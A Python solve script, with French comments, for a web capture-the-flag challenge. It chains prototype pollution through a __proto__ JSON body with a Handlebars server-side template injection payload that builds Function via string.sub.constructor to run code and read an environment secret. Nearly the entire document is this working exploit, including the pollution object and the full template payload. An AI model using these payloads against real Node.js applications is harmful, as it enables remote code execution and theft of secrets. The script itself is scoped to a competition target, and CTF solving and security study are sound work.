#!/usr/bin/env python3
"""Elden Lord: The Protectors of the Erdtree (web, id 115).

Le déploiement live expose l'app Express par joueur derrière l'« Omen Gate » du
proxy : POST /omen-gate/raise crée une instance et renvoie /omen-gate-<ward>/.
Le proxy résout <ward> via /api/omen-gate/resolve puis reverse-proxy le reste
vers le pod Protectors (routes /morgott, /radagon, etc.).

Exploit :
  1. POST /morgott/configure avec un corps JSON contenant __proto__ pour
     polluer Object.prototype via deepMerge() :
       - clearance = 5  -> /morgott/sanctum croit que gate.clearance >= 5 et
         renvoie la première moitié du flag ;
       - allowProtoPropertiesByDefault / allowProtoMethodsByDefault = true,
         allowedProtoMethods.constructor = true ->
         Handlebars 4.7.8 laisse passer l'accès aux propriétés/méthodes héritées.
     (deepMerge récurse ensuite sur Object.prototype.pollué et renvoie 500
      RangeError, mais la pollution est déjà en place dans le processus.)
  2. GET /morgott/sanctum -> firstHalf.
  3. POST /radagon/pray avec le payload Handlebars bien connu qui construit
     Function via string.sub.constructor, exécute
     `return process.env.RADAGON_FLAG`, et l'affiche -> secondHalf.
  4. Flag final = shellmates{firstHalf_secondHalf}, conformément au message du
     serveur : "speak thyself whole as shellmates{first_second}".
"""
import json
import os
import re
import secrets
import time
import urllib3
import requests

urllib3.disable_warnings()
BASE = os.environ.get("BASE", "https://web-elden-lord.challenges.bsides.shellmates.club")
HERE = os.path.dirname(os.path.abspath(__file__))


def main():
    s = requests.Session()
    s.verify = False
    s.headers["Connection"] = "close"

    u = "herald" + secrets.token_hex(4)
    r = s.post(BASE + "/register", data={"username": u, "email": u + "@x.com", "password": "Password123"}, timeout=20)
    print("[*] Compte créé :", u, r.status_code, r.text[:80])

    # --- 1. Omen Gate : instance Protectors par joueur ---
    gate_path = None
    for _ in range(20):
        r = s.post(BASE + "/omen-gate/raise", json={}, timeout=20)
        j = r.json()
        gate_path = j.get("path")
        print("[*] omen-gate/raise :", r.status_code, j.get("ready"), gate_path)
        if j.get("ready"):
            break
        time.sleep(1.5)
    if not gate_path:
        raise SystemExit("[-] Omen Gate indisponible")
    G = BASE + gate_path.rstrip("/")

    # --- 2. Prototype pollution via deepMerge ---
    pollute = {
        "__proto__": {
            "clearance": 5,
            "allowProtoPropertiesByDefault": True,
            "allowProtoMethodsByDefault": True,
            "allowedProtoMethods": {
                "constructor": True,
                "__defineGetter__": True,
                "__defineSetter__": True,
                "__lookupGetter__": True,
            },
            "allowedProtoProperties": {"__proto__": True},
        }
    }
    r = s.post(G + "/morgott/configure", json=pollute, timeout=20)
    print("[*] /morgott/configure (pollution) :", r.status_code, "(500 RangeError attendu, la pollution persiste)")

    r = s.get(G + "/morgott/sanctum", timeout=20)
    print("[*] /morgott/sanctum :", r.status_code, r.text)
    first = r.json().get("firstHalf")
    if not first or first == "MORGOTT_FLAG_NOT_SET":
        raise SystemExit("[-] Première moitié non récupérée")

    # --- 3. Handlebars RCE via pollution pour lire process.env.RADAGON_FLAG ---
    prayer = '''{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return process.env.RADAGON_FLAG"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}'''
    r = s.post(G + "/radagon/pray", json={"prayer": prayer}, timeout=20)
    print("[*] /radagon/pray :", r.status_code, r.text[:600])
    resp = r.json().get("response", "")
    # La dernière ligne non vide contient la valeur de RADAGON_FLAG
    second = None
    for line in reversed(resp.splitlines()):
        tok = line.strip()
        if tok:
            second = tok
            break
    if not second:
        m = re.findall(r"[A-Za-z0-9_]{6,}", resp)
        second = m[-1] if m else None
    if not second:
        raise SystemExit("[-] Seconde moitié non récupérée")

    flag = f"shellmates{{{first}_{second}}}"
    print(f"[+] firstHalf  = {first}")
    print(f"[+] secondHalf = {second}")
    print("[+] FLAG :", flag)
    open(os.path.join(HERE, "protectors_flag.txt"), "w").write(flag + "\n")
    return flag


if __name__ == "__main__":
    main()
